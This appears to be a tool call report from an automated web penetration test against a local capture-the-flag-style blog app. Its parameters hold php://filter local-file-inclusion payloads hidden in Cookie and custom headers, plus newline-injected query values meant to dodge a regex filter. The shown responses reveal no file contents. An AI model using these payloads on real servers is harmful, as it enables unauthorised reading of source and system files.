# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-12
- **Identifier**: preg_bypass_cookie_header_test
- **Call ID**: 3Ifmibr2Q5zLYhPGGiKJ0ZlzZj8

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32798
concurrent: 8
delay-seconds: 0
headers: |-
    X-Test: php://filter/convert.base64-encode/resource=/var/www/html/post.php
    Cookie: page=php://filter/convert.base64-encode/resource=/var/www/html/post.php
    X-Page: flag
https: "no"
max-body-size: 1024
method: GET
paths: |-
    /post.php?id=EternalBlue%0a
    /post.php?id=EternalBlue%0d
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
    /post.php?id=EternalBlue
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 8, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[info] [1/10] /post.php?id=EternalBlue%0a -> Status: 200, Size: 22 bytes
[info] [8/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [6/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [2/10] /post.php?id=EternalBlue%0d -> Status: 200, Size: 22 bytes
[info] [4/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [5/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [3/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [7/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [9/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] [10/10] /post.php?id=EternalBlue -> Status: 200, Size: 7600 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 10, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-1935301953.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 10
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /post.php?id=EternalBlue%0a
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:24 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #8 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:24 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #6 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #2 ---
Path: /post.php?id=EternalBlue%0d
Status: 200
Size: 22 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Content-Type: text/html; charset=UTF-8
Content-Length: 22

<p>Post not found.</p>

--- Request #4 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #5 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #3 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #7 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #9 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)

--- Request #10 ---
Path: /post.php?id=EternalBlue
Status: 200
Size: 7600 bytes
HTTPS: false
Response (truncated to 1024 bytes):
HTTP/1.1 200 OK
Date: Thu, 03 Dec 2026 08:15:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 7600


<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF8">
    <title>Encoder64 Blog | EternalBlue: Understanding the Exploit</title>
    <link href="https://cdn.jsdelivr.net/npm/bootstrap@5.3.0/dist/css/bootstrap.min.css" rel="stylesheet">
</head>
<body>
    <!-- Navigation Bar -->
    <nav class="navbar navbar-expand-lg navbar-light bg-light">
    <div class="container">
        <!-- Navbar content split into two halves with flexbox -->
        <div class="d-flex justify-content-between w-100">
            <!-- Left side with "Encoder64 Blog" -->
            <a class="navbar-brand" href="/index.php">Encoder64 Blog</a>

            <!-- Right side with navigation links and toggler button -->
            <div>
                <button class="navbar-toggler" type="button" data-bs-toggle="collapse" data-bs-ta
... (truncated)


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      /post.php?id=EternalBlue%0a                        200      22        
[info] 8      /post.php?id=EternalBlue                           200      7600      
[info] 6      /post.php?id=EternalBlue                           200      7600      
[info] 2      /post.php?id=EternalBlue%0d                        200      22        
[info] 4      /post.php?id=EternalBlue                           200      7600      
[info] 5      /post.php?id=EternalBlue                           200      7600      
[info] 3      /post.php?id=EternalBlue                           200      7600      
[info] 7      /post.php?id=EternalBlue                           200      7600      
[info] 9      /post.php?id=EternalBlue                           200      7600      
[info] 10     /post.php?id=EternalBlue                           200      7600      
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
